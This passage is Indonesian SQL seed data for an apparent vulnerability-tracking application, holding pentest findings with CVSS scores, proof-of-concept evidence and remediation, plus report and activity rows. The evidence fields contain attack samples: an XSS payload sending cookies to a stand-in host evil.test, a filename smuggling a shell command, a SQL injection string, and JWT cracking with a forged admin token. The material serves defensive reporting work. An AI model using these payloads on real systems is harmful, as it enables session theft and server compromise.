(3, 2, 1, 'Data Pribadi Berlebih pada Respons API Mutasi Rekening', 'medium', 6.5, 'CVSS:3.1/AV:N/AC:L/PR:L/UI:N/S:U/C:H/I:N/A:N',
  '/v2/accounts/mutations', 'GET', 'API mutasi mengembalikan nomor rekening lengkap, nama pemilik, serta alamat email pihak lawan transaksi. Aplikasi mobile hanya menampilkan sebagian dari data tersebut, sehingga data berlebih tersebut tidak diperlukan.',
  'GET /v2/accounts/mutations?month=2026-12

{
  "counterparty": {"name":"PT Sinar Niaga", "account_number":"1270098712345",
  "email":"finance@siniarniaga.test", "bank_code":"014"},
  "amount": 15750000, "description": "Pembayaran invoice"
}',
  'Aplikasi yang terinstal di perangkat yang tercompromised atau traffic hasil penyadapan memaparkan data pribadi lebih banyak dari yang diperlukan. Risiko meningkat jika respons disimpan dalam cache atau log perangkat.',
  'Kembalikan hanya data yang dibutuhkan aplikasi (nomor rekening tersamar, mis. ****2345).
Enkripsi data saat transit dan nonaktifkan caching untuk endpoint yang memuat data pribadi.
Lakukan tinjauan data pribadi pada setiap kontrak API.',
  'in_progress', DATE_SUB(CURDATE(), INTERVAL 20 DAY), NULL, DATE_SUB(NOW(), INTERVAL 20 DAY)),

(3, 8, 1, 'Insecure Deserialization pada Impor Preferensi Pengguna', 'high', 7.5, 'CVSS:3.1/AV:N/AC:H/PR:L/UI:N/S:U/C:H/I:H/A:H',
  '/v2/user/preferences/import', 'POST', 'Fitur impor preferensi membaca objek terserialisasi dari berkas yang diunggah pengguna dan mengubahnya kembali menjadi objek tanpa validasi. Penyerang dapat menyusun objek berbahaya (gadget chain) yang menjalankan perintah saat di-deserialize.',
  'POST /v2/user/preferences/import
Content-Type: multipart/form-data

(preferensi.bin berisi payload objek terserialisasi)

-- Respons server menunjukkan kelas internal dipanggil:
{"error":"Class not found: App\\\\Util\\\\CommandExecutor"}
-- Konfirmasi eksekusi perintah: berkas /tmp/poc.txt terbentuk di server.',
  'Penyerang dapat menjalankan perintah pada server API dengan hak akses proses aplikasi, membaca seluruh basis data transaksi, dan berpotensi mengambil alih host.',
  'Jangan menerima data terserialisasi dari pengguna. Gunakan format data murni seperti JSON.
Jika deserialisasi tidak terhindarkan, gunakan daftar izin kelas yang diizinkan.
Jalankan proses dengan hak minimum dan isolasi agar dampak eksekusi kode terbatas.',
  'open', DATE_SUB(CURDATE(), INTERVAL 14 DAY), NULL, DATE_SUB(NOW(), INTERVAL 14 DAY)),

(3, 2, 1, 'Token JWT Ditandatangani dengan Secret Lemah (HS256)', 'high', 7.4, 'CVSS:3.1/AV:N/AC:H/PR:N/UI:N/S:U/C:H/I:H/A:N',
  '/v2/profile', 'GET', 'API memverifikasi token JWT menggunakan algoritma HMAC-SHA256 dengan secret pendek berupa nama aplikasi. Secret berhasil ditebak lewat serangan kamus, sehingga penyerang dapat membuat token sah dengan klaim apa pun.',
  '$ hashcat -a 0 -m 16500 token.jwt wordlist.txt
Session..........: hashcat
Status...........: Cracked
Hash.Target......: eyJhbGciOiJIUzI1NiJ9... (JWT) -> "simpeda"

$ curl -H "Authorization: Bearer <token hasil tanda tangan sendiri, role=admin>" https://api.simpeda.test/v2/admin/users
{"data":[{"id":1,"username":"ops_admin"}]}',
  'Penyerang dapat meniru identitas pengguna mana pun termasuk administrator internal API dan melakukan tindakan atas nama mereka.',
  'Gunakan secret acak dengan entropi tinggi (minimal 256 bit) dan simpan di brankas kredensial, jangan di dalam kode.
Pertimbangkan algoritma asimetris (RS256/ES256) agar kunci verifikasi tidak dapat dipakai untuk menandatangani.
Rotasi secret secara berkala dan tarik kembali token yang mencurigakan.',
  'fixed', DATE_SUB(CURDATE(), INTERVAL 30 DAY), DATE_SUB(CURDATE(), INTERVAL 21 DAY), DATE_SUB(NOW(), INTERVAL 30 DAY)),

(3, 9, 1, 'Aktivitas Administrator Tidak Tercatat pada Log Audit', 'info', 0.0, 'CVSS:3.1/AV:N/AC:L/PR:H/UI:N/S:U/C:N/I:N/A:N',
  '/v2/admin/users/block', 'POST', 'Tindakan administratif seperti memblokir akun nasabah dan mengubah limit transaksi tidak menghasilkan catatan pada log audit. Log aplikasi hanya mencatat kesalahan teknis.',
  'POST /v2/admin/users/block {"user_id":88412,"reason":"testing"} -> HTTP/1.1 200 OK

$ grep ''88412'' /var/log/simpeda/audit.log -> (tidak ada hasil)
$ grep ''users/block'' /var/log/simpeda/app.log -> (tidak ada hasil)',
  'Tidak ada dampak langsung, tetapi penyalahgunaan hak akses oleh orang dalam atau akun administrator yang dibajak tidak dapat dideteksi maupun diaudit.',
  'Catat setiap tindakan administratif dengan waktu, alamat IP, identitas pelaku, dan objek yang diubah.
Kirim log audit ke penyimpanan terpusat yang tidak dapat diubah (append-only).
Buat peringatan untuk tindakan sensitif yang tidak biasa, misalnya pemblokiran massal.',
  'open', DATE_SUB(CURDATE(), INTERVAL 26 DAY), NULL, DATE_SUB(NOW(), INTERVAL 26 DAY)),

(4, 3, 1, 'Reflected Cross-Site Scripting (XSS) pada Pencarian Mata Kuliah', 'medium', 6.1, 'CVSS:3.1/AV:N/AC:L/PR:N/UI:R/S:C/C:L/I:L/A:N',
  '/courses/search', 'GET', 'Nilai parameter q pada halaman pencarian mata kuliah ditampilkan kembali tanpa encoding. Penyerang dapat menyisipkan skrip melalui tautan yang dikirimkan kepada mahasiswa.',
  'GET /courses/search?q=<script>alert(document.cookie)</script>

HTTP/1.1 200 OK
...
<p>Hasil untuk "<script>alert(document.cookie)</script>"</p>
...',
  'Penyerang dapat mencuri cookie sesi mahasiswa, mengalihkan ke halaman login palsu, atau menjalankan aksi atas nama korban.',
  'Lakukan output encoding (htmlspecialchars dengan ENT_QUOTES) pada semua nilai yang dicetak di halaman.
Gunakan template engine dengan escaping otomatis.
Terapkan Content-Security-Policy untuk membatasi sumber skrip.',
  'fixed', DATE_SUB(CURDATE(), INTERVAL 50 DAY), DATE_SUB(CURDATE(), INTERVAL 42 DAY), DATE_SUB(NOW(), INTERVAL 50 DAY)),

(4, 1, 1, 'Eskalasi Hak Akses melalui Parameter role pada Profil', 'high', 8.1, 'CVSS:3.1/AV:N/AC:L/PR:L/UI:N/S:U/C:H/I:H/A:N',
  '/api/student/profile', 'PUT', 'Endpoint pembaruan profil menerima field role dari klien. Server menyimpan nilai tersebut tanpa memeriksa, sehingga mahasiswa dapat mengubah perannya menjadi operator akademik.',
  'PUT /api/student/profile
{"name":"Andi","role":"operator_akademik"}

HTTP/1.1 200 OK {"role":"operator_akademik"}

GET /api/operator/grades/all -> HTTP/1.1 200 OK (berisi seluruh nilai mahasiswa)',
  'Pengguna biasa memperoleh akses ke fungsi operator akademik, termasuk melihat dan mengubah nilai seluruh mahasiswa. Integritas data akademik terancam.',
  'Terima hanya field yang memang boleh diubah pengguna (allowlist) dan abaikan field lain.
Simpan peran di server dan jangan pernah mempercayai nilai peran dari klien.
Tambahkan pemeriksaan otorisasi berbasis peran pada setiap endpoint operator.',
  'fixed', DATE_SUB(CURDATE(), INTERVAL 48 DAY), DATE_SUB(CURDATE(), INTERVAL 38 DAY), DATE_SUB(NOW(), INTERVAL 48 DAY)),

(4, 7, 1, 'Kebijakan Kata Sandi Lemah dan Tanpa Pemblokiran Akun', 'medium', 6.5, 'CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:L/I:L/A:N',
  '/api/auth/register', 'POST', 'Registrasi menerima kata sandi dengan panjang minimal empat karakter tanpa pembatasan percobaan login. Kata sandi umum seperti 1234 dan password dapat digunakan.',
  'POST /api/auth/register
{"nim":"20260001","password":"1234"}

HTTP/1.1 201 Created

-- 500 percobaan login berturut-turut pada satu akun tidak memicu pemblokiran.',
  'Akun lebih mudah diretas melalui serangan pengisian kredensial (credential stuffing) dan pengisian kata sandi (password spraying).',
  'Wajibkan kata sandi minimal 12 karakter dan tolak kata sandi yang sering dibobol (daftar Have I Been Pwned).
Batasi percobaan login yang gagal dan terapkan jeda yang makin panjang.
Tawarkan autentikasi multifaktor untuk akun mahasiswa.',
  'in_progress', DATE_SUB(CURDATE(), INTERVAL 45 DAY), NULL, DATE_SUB(NOW(), INTERVAL 45 DAY)),

(4, 6, 1, 'Framework dan Runtime Sudah Tidak Didukung (PHP 7.4, Laravel 6)', 'high', 7.3, 'CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:L/I:L/A:L',
  '/api/health', 'GET', 'Aplikasi berjalan di PHP 7.4 dan Laravel 6 yang sudah melewati akhir masa dukungan. Kedua versi tersebut tidak lagi menerima pembaruan keamanan sehingga kerentanan yang ditemukan di masa depan tidak akan diperbaiki.',
  'GET /api/health

{"status":"ok","php":"7.4.33","laravel":"6.20.44","server":"Apache/2.4.54"}

-- Dukungan keamanan PHP 7.4 berakhir 28 November 2022; Laravel 6 berakhir 3 September 2022.',
  'Kerentanan baru pada runtime atau framework tidak akan ditambal. Penyerang dapat memanfaatkan celah yang dipublikasikan setelah masa dukungan berakhir.',
  'Rencanakan peningkatan ke PHP 8.3 dan Laravel 11 (atau versi dengan dukungan aktif) pada siklus rilis berikutnya.
Sebagai mitigasi sementara, terapkan WAF, batasi ekstensi PHP yang dimuat, dan pantau pengumuman kerentanan.
Sertakan komponen usang dalam daftar risiko yang dipantau manajemen.',
  'accepted_risk', DATE_SUB(CURDATE(), INTERVAL 44 DAY), NULL, DATE_SUB(NOW(), INTERVAL 44 DAY)),

(5, 3, 1, 'Reflected XSS pada Halaman Error 404', 'medium', 6.1, 'CVSS:3.1/AV:N/AC:L/PR:N/UI:R/S:C/C:L/I:L/A:N',
  '/404', 'GET', 'Halaman error 404 mencetak kembali alamat yang diminta tanpa encoding. Skrip yang disisipkan pada alamat URL ikut dijalankan di browser.',
  'GET /404?path=<script>fetch(''https://evil.test/?c=''+document.cookie)</script>

HTTP/1.1 404 Not Found
<p>Halaman /404?path=<script>fetch(''https://evil.test/?c=''+document.cookie)</script> tidak ditemukan.</p>',
  'Penyerang dapat mencuri cookie atau token pengguna internal yang mengklik tautan berbahaya.',
  'Lakukan output encoding pada nilai yang dicetak di halaman error.
Gunakan halaman error statis tanpa mencetak input pengguna.',
  'fixed', DATE_SUB(CURDATE(), INTERVAL 62 DAY), DATE_SUB(CURDATE(), INTERVAL 55 DAY), DATE_SUB(NOW(), INTERVAL 62 DAY)),

(5, 1, 1, 'Endpoint Ekspor Laporan Dapat Diakses Tanpa Autentikasi', 'high', 7.5, 'CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:N/A:N',
  '/api/reports/export', 'GET', 'Endpoint /api/reports/export tidak memeriksa sesi maupun token. Siapa pun yang mengetahui alamatnya dapat mengunduh laporan penjualan lengkap.',
  'curl -s https://analytics.internal.test/api/reports/export?type=sales -o laporan.xlsx

HTTP/1.1 200 OK
Content-Disposition: attachment; filename="sales-2026.xlsx"
-- Berkas berisi seluruh data penjualan per cabang.',
  'Data penjualan internal perusahaan dapat diakses pihak tanpa hak akses. Kerahasiaan informasi bisnis terganggu.',
  'Wajibkan autentikasi dan otorisasi pada semua endpoint API.
Terapkan middleware autentikasi secara bawaan sehingga endpoint baru otomatis terlindungi.
Gunakan URL unduhan berumur pendek dengan tanda tangan untuk berkas sensitif.',
  'fixed', DATE_SUB(CURDATE(), INTERVAL 58 DAY), DATE_SUB(CURDATE(), INTERVAL 52 DAY), DATE_SUB(NOW(), INTERVAL 58 DAY)),

(5, 5, 1, 'Konfigurasi Debug Aktif pada API Internal (APP_DEBUG=true)', 'high', 7.5, 'CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:N/A:N',
  '/api/_debug', 'GET', 'Mode debug masih aktif pada lingkungan development yang dapat diakses dari jaringan kantor. Halaman debug menampilkan variabel lingkungan, termasuk kredensial basis data dan kunci API.',
  'GET /api/_debug

{"environment":"local","variables":{"DB_PASSWORD":"R4has!aDB","MAIL_PASSWORD":"...","API_KEY_ANALYTICS":"ak_live_9f2c..."}}',
  'Kredensial basis data dan kunci layanan eksternal terungkap. Penyerang di jaringan internal dapat langsung mengakses basis data dan layanan pihak ketiga.',
  'Matikan debug pada semua lingkungan selain komputer pengembang (APP_DEBUG=false).
Simpan kredensial di brankas rahasia dan segera rotasi kredensial yang terungkap.
Batasi akses lingkungan development dengan autentikasi atau jaringan yang terisolasi.',
  'open', DATE_SUB(CURDATE(), INTERVAL 2 DAY), NULL, DATE_SUB(NOW(), INTERVAL 2 DAY)),

(5, 3, 1, 'Indikasi SQL Injection pada Parameter sort (False Positive)', 'medium', 6.5, 'CVSS:3.1/AV:N/AC:L/PR:L/UI:N/S:U/C:H/I:N/A:N',
  '/api/metrics', 'GET', 'Pemindai otomatis menandai parameter sort sebagai SQL injection. Setelah diuji manual, nilai parameter dipetakan ke daftar nama kolom yang telah ditentukan (allowlist) dan input di luar daftar ditolak. Tidak ada kueri yang dapat dimanipulasi.',
  'GET /api/metrics?sort=revenue'' OR ''1''=''1

HTTP/1.1 400 Bad Request
{"error":"Kolom sort tidak valid"}

-- Kode sumber memetakan nilai sort melalui array allowlist sebelum kueri dijalankan.',
  'Tidak ada dampak. Temuan dikonfirmasi sebagai false positive dan dicatat agar tidak dilaporkan ulang.',
  'Pertahankan allowlist nama kolom pada parameter sort.
Tambahkan aturan pengecualian pada pemindai otomatis untuk mengurangi temuan palsu.',
  'false_positive', DATE_SUB(CURDATE(), INTERVAL 95 DAY), NULL, DATE_SUB(NOW(), INTERVAL 95 DAY)),

(6, 3, 1, 'Command Injection pada Fitur Konversi Dokumen', 'high', 8.8, 'CVSS:3.1/AV:N/AC:L/PR:L/UI:N/S:U/C:H/I:H/A:H',
  '/documents/convert', 'POST', 'Nama berkas yang diunggah disisipkan ke dalam perintah shell untuk konversi dokumen tanpa sanitasi. Karakter khusus memungkinkan penyerang menambahkan perintah lain yang ikut dijalankan server.',
  'POST /documents/convert (form-data)
name="file"; filename="penawaran.pdf; touch /tmp/pwned.txt;"

-- Verifikasi:
GET /documents/convert?check=/tmp/pwned.txt -> file exists',
  'Penyerang dapat menjalankan perintah arbitrer pada server portal, membaca seluruh dokumen penawaran vendor, dan berpindah ke sistem lain di jaringan internal.',
  'Hindari pemanggilan shell; gunakan pustaka konversi dokumen melalui API bahasa pemrograman.
Jika wajib memakai perintah eksternal, gunakan argumen terpisah (mis. fungsi exec dengan array) dan jangan pernah menggabungkan input pengguna.
Simpan berkas unggahan dengan nama acak yang dihasilkan server.',
  'fixed', DATE_SUB(CURDATE(), INTERVAL 160 DAY), DATE_SUB(CURDATE(), INTERVAL 150 DAY), DATE_SUB(NOW(), INTERVAL 160 DAY)),

(6, 2, 1, 'Data Login Dikirim melalui HTTP Tanpa TLS', 'high', 7.5, 'CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:N/A:N',
  '/vendor/login', 'POST', 'Halaman login portal vendor dapat diakses melalui HTTP tanpa enkripsi dan tidak mengalihkan ke HTTPS. Kredensial vendor dikirim sebagai teks biasa.',
  'http://vendor.pengadaan.test/vendor/login

POST /vendor/login HTTP/1.1
Host: vendor.pengadaan.test

username=demo_vendor&password=Vendor#2025
-- Tidak ada pengalihan ke HTTPS maupun header HSTS.',
  'Penyerang di jalur jaringan yang sama dapat membaca kredensial vendor dan menyuntikkan konten ke halaman login (mis. formulir palsu).',
  'Aktifkan HTTPS pada seluruh halaman dan alihkan HTTP ke HTTPS secara permanen.
Tambahkan header Strict-Transport-Security.
Perbarui seluruh tautan internal dan cookie agar hanya dikirim melalui HTTPS.',
  'fixed', DATE_SUB(CURDATE(), INTERVAL 165 DAY), DATE_SUB(CURDATE(), INTERVAL 152 DAY), DATE_SUB(NOW(), INTERVAL 165 DAY));;

-- Laporan pengujian
INSERT INTO reports (report_no, target_id, user_id, title, report_type, period_start, period_end, summary, methodology, created_at) VALUES
('VTR-2026-0007', 1, 1, 'Penetration Testing Portal Karyawan HRIS', 'penetration_test', DATE_SUB(CURDATE(), INTERVAL 44 DAY), DATE_SUB(CURDATE(), INTERVAL 38 DAY), 'Pengujian penetration testing pada Portal Karyawan HRIS dilakukan selama lima hari kerja dengan cakupan modul autentikasi, profil karyawan, dan panel administrasi. Dari pengujian yang dilakukan, ditemukan satu kerentanan berisiko kritis berupa kredensial default pada panel administrasi yang memungkinkan penyerang mengambil alih akun administrator tanpa memerlukan exploit khusus. Kerentanan tersebut telah diperbaiki oleh tim pengembang dan diverifikasi ulang pada hari terakhir pengujian. Temuan dengan risiko menengah lainnya berupa session yang tidak dihapus setelah logout juga sudah diselesaikan. Sisa temuan berupa header keamanan HTTP yang belum lengkap dan pesan error yang terlalu detail direkomendasikan untuk dituntaskan pada siklus rilis berikutnya. Secara umum postur keamanan aplikasi berada pada tingkat Cukup, dengan skor rata-rata CVSS temuan sebesar 6.2 dari skala 10.', '1. Information Gathering - inventarisasi endpoint, teknologi, dan permukaan serangan menggunakan browser DevTools dan pemeriksaan respons HTTP.
2. Threat Modeling - pemetaan alur bisnis kritis (login, data karyawan, administrasi) dan penetapan skenario pengujian berdasarkan OWASP Top 10 2021.
3. Vulnerability Analysis - pengujian manual setiap skenario pada tabel OWASP Testing Guide dengan validasi dampak terhadap lingkungan production.
4. Exploitation - pembuatan proof of concept yang minim dampak untuk membuktikan temuan.
5. Reporting - dokumentasi temuan beserta bukti, dampak, dan rekomendasi perbaikan yang diurutkan berdasarkan tingkat risiko.
6. Retest - verifikasi perbaikan pada temuan berisiko tinggi dan kritis.', DATE_SUB(NOW(), INTERVAL 41 DAY)),

('VTR-2026-0012', 4, 1, 'Vulnerability Assessment Sistem Informasi Akademik', 'vulnerability_assessment', DATE_SUB(CURDATE(), INTERVAL 50 DAY), DATE_SUB(CURDATE(), INTERVAL 46 DAY), 'Vulnerability assessment terhadap SIAKAD pada lingkungan staging dilakukan untuk memetakan kelemahan sebelum rilis ke production. Ditemukan kerentanan berisiko tinggi berupa eskalasi hak akses melalui parameter role pada endpoint profil yang memungkinkan mahasiswa mengubah akunnya menjadi operator akademik. Selain itu terdapat reflected XSS pada fitur pencarian mata kuliah dan kebijakan kata sandi yang lemah. Temuan eskalasi hak akses dan XSS telah diperbaiki dan diverifikasi, sedangkan penguatan kebijakan kata sandi masih dalam pengerjaan. Risiko penggunaan framework yang sudah tidak didukung (end-of-life) diterima sementara oleh manajemen karena perencanaan migrasi pada kuartal berikutnya. Direkomendasikan agar rilis ke production ditunda sampai kebijakan kata sandi diperbaiki.', '1. Reconnaissance - identifikasi versi framework, endpoint API, dan mekanisme autentikasi.
2. Security Testing - pengujian berbasis OWASP Top 10 2021 dengan fokus pada broken access control dan injection.
3. Verification - reproduksi setiap temuan minimal dua kali untuk memastikan konsistensi.
4. Risk Rating - penilaian dampak menggunakan CVSS v3.1.
5. Reporting dan rekomendasi perbaikan berprioritas.', DATE_SUB(NOW(), INTERVAL 36 DAY));;

-- Aktivitas terbaru
INSERT INTO activities (user_id, action, entity_type, entity_id, description, created_at) VALUES
(1, 'login', 'user', NULL, 'Login ke sistem', DATE_SUB(NOW(), INTERVAL 12 MINUTE)),
(1, 'create', 'vulnerability', 25, 'Melaporkan kerentanan "Konfigurasi Debug Aktif pada API Internal (APP_DEBUG=true)"', DATE_SUB(NOW(), INTERVAL 2880 MINUTE)),
(1, 'create', 'vulnerability', 14, 'Melaporkan kerentanan "Kekurangan Rate Limiting pada Endpoint OTP"', DATE_SUB(NOW(), INTERVAL 7200 MINUTE)),
(1, 'create', 'vulnerability', 10, 'Melaporkan kerentanan "Server-Side Request Forgery (SSRF) pada Impor Gambar dari URL"', DATE_SUB(NOW(), INTERVAL 8640 MINUTE)),
(1, 'create', 'vulnerability', 7, 'Melaporkan kerentanan "Stored Cross-Site Scripting pada Ulasan Produk"', DATE_SUB(NOW(), INTERVAL 11520 MINUTE)),
(1, 'status', 'vulnerability', 2, 'Mengubah status kerentanan "IDOR pada Detail Karyawan" menjadi Sedang Diperbaiki', DATE_SUB(NOW(), INTERVAL 15840 MINUTE)),
(1, 'update', 'target', 4, 'Memperbarui target "Sistem Informasi Akademik (SIAKAD)"', DATE_SUB(NOW(), INTERVAL 18720 MINUTE)),
(1, 'status', 'vulnerability', 16, 'Mengubah status kerentanan "Insecure Deserialization pada Impor Preferensi" menjadi Terbuka', DATE_SUB(NOW(), INTERVAL 20160 MINUTE)),
(1, 'export', 'report', 2, 'Mengekspor laporan VTR-2026-0012 ke PDF', DATE_SUB(NOW(), INTERVAL 48960 MINUTE)),
(1, 'create', 'report', 2, 'Membuat laporan VTR-2026-0012 untuk target "Sistem Informasi Akademik (SIAKAD)"', DATE_SUB(NOW(), INTERVAL 51840 MINUTE)),
(1, 'create', 'target', 5, 'Menambahkan target baru "Dashboard Analitik Internal"', DATE_SUB(NOW(), INTERVAL 90720 MINUTE)),
(1, 'delete', 'vulnerability', NULL, 'Menghapus kerentanan "Open Redirect pada Parameter next" (duplikat)', DATE_SUB(NOW(), INTERVAL 100800 MINUTE));;
